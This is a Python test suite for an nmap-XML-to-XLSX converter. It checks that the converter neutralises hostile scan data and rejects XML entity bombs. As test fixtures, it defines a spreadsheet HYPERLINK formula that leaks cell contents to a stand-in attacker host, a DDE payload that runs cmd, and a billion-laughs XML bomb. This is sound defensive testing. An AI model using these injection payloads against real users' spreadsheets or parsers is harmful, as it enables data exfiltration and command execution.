"""End-to-end tests for nmap-converter.py.

Each test runs the script the way a user would and inspects the generated
XLSX file directly (it is a zip of XML parts), so only the standard library
is needed.
"""

import importlib.util
import os
import subprocess
import sys
import tempfile
import unittest
import xml.etree.ElementTree as ET
import zipfile
from xml.sax.saxutils import quoteattr

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCRIPT = os.path.join(ROOT, "nmap-converter.py")
SCANME = os.path.join(ROOT, "testfiles", "scanme.xml")

NS = {"m": "http://schemas.openxmlformats.org/spreadsheetml/2006/main"}
SHEETS = {"Summary": "xl/worksheets/sheet1.xml",
          "Hosts": "xl/worksheets/sheet2.xml",
          "Results": "xl/worksheets/sheet3.xml"}
MAX_CELL_CHARS = 32767

# Values a hostile scanned host controls: PTR name, service banner fields,
# NSE script output.
FORMULA_PTR = '=HYPERLINK("http://evil.example/?"&B2,"click")'
DDE_PRODUCT = "=cmd|' /C calc'!A0"
URL_VERSION = "http://evil.example/x"
PLUS_OUTPUT = "+SUM(1,1)"


def hostile_report(long_output_chars=40000):
    long_output = "A" * long_output_chars
    return f"""<?xml version="1.0"?>
<nmaprun scanner="nmap" args="nmap -sV target" start="1" version="7.94" xmloutputversion="1.05">
<scaninfo type="syn" protocol="tcp" numservices="1" services="22"/>
<host starttime="1" endtime="2"><status state="up" reason="syn-ack"/>
<address addr="192.0.2.5" addrtype="ipv4"/>
<hostnames><hostname name={quoteattr(FORMULA_PTR)} type="PTR"/></hostnames>
<ports><port protocol="tcp" portid="22"><state state="open" reason="syn-ack" reason_ttl="64"/>
<service name="ssh" product={quoteattr(DDE_PRODUCT)} version={quoteattr(URL_VERSION)} conf="bogus" method="probed"/>
<script id="long" output="{long_output}"/>
<script id="no-output"/>
</port></ports>
<hostscript><script id="hs" output={quoteattr(PLUS_OUTPUT)}/></hostscript>
</host>
<runstats><finished time="2" timestr="x" elapsed="1" summary="x" exit="success"/><hosts up="1" down="0" total="1"/></runstats>
</nmaprun>
"""


BILLION_LAUGHS = """<?xml version="1.0"?>
<!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>
<nmaprun scanner="nmap" args="&c;" start="1" version="7"><runstats><finished time="2"/><hosts up="0" down="0" total="0"/></runstats></nmaprun>
"""


class Workbook:
    """Minimal reader for the parts of an XLSX file the tests need."""

    def __init__(self, path):
        with zipfile.ZipFile(path) as z:
            self.parts = {name: z.read(name) for name in z.namelist()}
        strings = ET.fromstring(self.parts.get("xl/sharedStrings.xml", b"<sst/>"))
        self.strings = ["".join(t.text or "" for t in si.iter(f"{{{NS['m']}}}t"))
                        for si in strings.findall("m:si", NS)]

    def sheet(self, name):
        return ET.fromstring(self.parts[SHEETS[name]])

    def rows(self, name):
        """Return the sheet as a list of rows, each a dict {column letter: value}."""
        result = []
        for row in self.sheet(name).iter(f"{{{NS['m']}}}row"):
            cells = {}
            for c in row.findall("m:c", NS):
                col = "".join(ch for ch in c.get("r") if ch.isalpha())
                v = c.find("m:v", NS)
                if v is None:
                    cells[col] = None
                elif c.get("t") == "s":
                    cells[col] = self.strings[int(v.text)]
                else:
                    cells[col] = v.text
            result.append(cells)
        return result

    def row_numbers(self, name):
        return [int(row.get("r")) for row in self.sheet(name).iter(f"{{{NS['m']}}}row")]

    def formula_count(self):
        return sum(len(self.sheet(n).findall(".//m:f", NS)) for n in SHEETS)

    def hyperlink_count(self):
        return sum(len(self.sheet(n).findall(".//m:hyperlink", NS)) for n in SHEETS)

    def autofilter(self, name):
        node = self.sheet(name).find("m:autoFilter", NS)
        return None if node is None else node.get("ref")

    def validations(self, name):
        return [dv.get("sqref") for dv in self.sheet(name).iter(f"{{{NS['m']}}}dataValidation")]


class ConverterTestCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = self._tmp.name

    def tearDown(self):
        self._tmp.cleanup()

    def write(self, name, content):
        path = os.path.join(self.tmp, name)
        with open(path, "w", encoding="utf-8") as f:
            f.write(content)
        return path

    def run_converter(self, *args):
        return subprocess.run([sys.executable, SCRIPT, *args],
                              capture_output=True, text=True, timeout=60)

    def convert(self, *reports, output="out.xlsx"):
        out = os.path.join(self.tmp, output)
        proc = self.run_converter("-o", out, *reports)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        return Workbook(out), proc


class TestScanme(ConverterTestCase):
    def test_converts_sample_report(self):
        wb, _ = self.convert(SCANME)

        summary = wb.rows("Summary")
        self.assertEqual(len(summary), 2)
        self.assertEqual(summary[1]["A"], "scanme.xml")

        hosts = wb.rows("Hosts")
        self.assertEqual(len(hosts), 2)
        self.assertEqual(hosts[1]["C"], "45.33.32.156")

        results = wb.rows("Results")
        self.assertEqual(results[0]["A"], "Host")
        self.assertEqual(results[0]["P"], "Notes")
        self.assertEqual(len(results) - 1, 5)
        self.assertTrue(all(r["O"] == "N/A" for r in results[1:]))

    def test_filters_cover_all_columns(self):
        wb, _ = self.convert(SCANME)
        self.assertEqual(wb.autofilter("Hosts"), "A1:F1")
        self.assertEqual(wb.autofilter("Results"), "A1:P1")


class TestHostileInput(ConverterTestCase):
    def setUp(self):
        super().setUp()
        self.wb, self.proc = self.convert(self.write("hostile.xml", hostile_report()))

    def test_no_formulas_or_hyperlinks(self):
        self.assertEqual(self.wb.formula_count(), 0)
        self.assertEqual(self.wb.hyperlink_count(), 0)
        for rel in (n for n in self.wb.parts if n.endswith(".rels")):
            self.assertNotIn(b"hyperlink", self.wb.parts[rel])

    def test_payloads_stored_as_literal_text(self):
        for payload in (FORMULA_PTR, DDE_PRODUCT, URL_VERSION, PLUS_OUTPUT):
            self.assertIn(payload, self.wb.strings)

    def test_long_cell_truncated_with_marker(self):
        long_cells = [s for s in self.wb.strings if s.startswith("AAAA")]
        self.assertEqual(len(long_cells), 1)
        self.assertLessEqual(len(long_cells[0]), MAX_CELL_CHARS)
        self.assertIn("truncated by nmap-converter", long_cells[0])
        self.assertIn("Truncated cell", self.proc.stderr)

    def test_malformed_fields_do_not_crash(self):
        results = self.wb.rows("Results")
        by_method = {r.get("I"): r for r in results[1:]}
        self.assertIsNone(by_method["probed"].get("J"))  # conf="bogus" -> blank
        self.assertEqual(by_method["no-output"].get("N") or "", "")  # no output -> empty


class TestInjectionLayers(unittest.TestCase):
    """Each defence must hold on its own, not only in combination."""

    @classmethod
    def setUpClass(cls):
        spec = importlib.util.spec_from_file_location("nmap_converter", SCRIPT)
        cls.module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(cls.module)

    def test_workbook_disables_formula_and_url_detection(self):
        with tempfile.TemporaryDirectory() as tmp:
            workbook = self.module.create_workbook(os.path.join(tmp, "x.xlsx"))
            self.assertIs(workbook.strings_to_formulas, False)
            self.assertIs(workbook.strings_to_urls, False)
            workbook.close()

    def test_write_cell_always_writes_text_as_string(self):
        calls = []

        class Sheet:
            def __getattr__(self, method):
                return lambda *args: calls.append(method)

        self.module.write_cell(Sheet(), 0, 0, DDE_PRODUCT)
        self.assertEqual(calls, ["write_string"])


class TestMultipleReports(ConverterTestCase):
    def test_merges_reports_without_overlapping_validation(self):
        wb, _ = self.convert(SCANME, self.write("hostile.xml", hostile_report(10)))
        self.assertEqual(wb.row_numbers("Summary"), [1, 2, 3])
        self.assertEqual(wb.row_numbers("Results"), list(range(1, 11)))
        self.assertEqual(wb.validations("Results"), ["O2:O6", "O7:O10"])


class TestCommandLine(ConverterTestCase):
    def test_refuses_to_overwrite_without_force(self):
        out = self.write("existing.xlsx", "keep me")
        proc = self.run_converter("-o", out, SCANME)
        self.assertEqual(proc.returncode, 2)
        self.assertIn("--force", proc.stderr)
        with open(out, encoding="utf-8") as f:
            self.assertEqual(f.read(), "keep me")

    def test_overwrites_with_force(self):
        out = self.write("existing.xlsx", "replace me")
        proc = self.run_converter("--force", "-o", out, SCANME)
        self.assertEqual(proc.returncode, 0, proc.stderr)
        self.assertTrue(zipfile.is_zipfile(out))

    def test_requires_output(self):
        proc = self.run_converter(SCANME)
        self.assertEqual(proc.returncode, 2)

    def test_rejects_entity_expansion(self):
        out = os.path.join(self.tmp, "bomb.xlsx")
        proc = self.run_converter("-o", out, self.write("bomb.xml", BILLION_LAUGHS))
        self.assertEqual(proc.returncode, 1)
        self.assertIn("Failed to parse", proc.stderr)
        self.assertFalse(os.path.exists(out))

    def test_missing_file_fails_cleanly(self):
        out = os.path.join(self.tmp, "x.xlsx")
        proc = self.run_converter("-o", out, os.path.join(self.tmp, "nope.xml"))
        self.assertEqual(proc.returncode, 1)
        self.assertIn("Failed to parse", proc.stderr)
        self.assertNotIn("Traceback", proc.stderr)

    def test_converts_interrupted_scan(self):
        with open(SCANME, encoding="utf-8") as f:
            lines = [line for line in f
                     if not line.startswith(("</nmaprun>", "<runstats", "<finished",
                                             "<hosts ", "</runstats>"))]
        wb, _ = self.convert(self.write("partial.xml", "".join(lines)))
        self.assertEqual(len(wb.rows("Results")) - 1, 5)


if __name__ == "__main__":
    unittest.main()
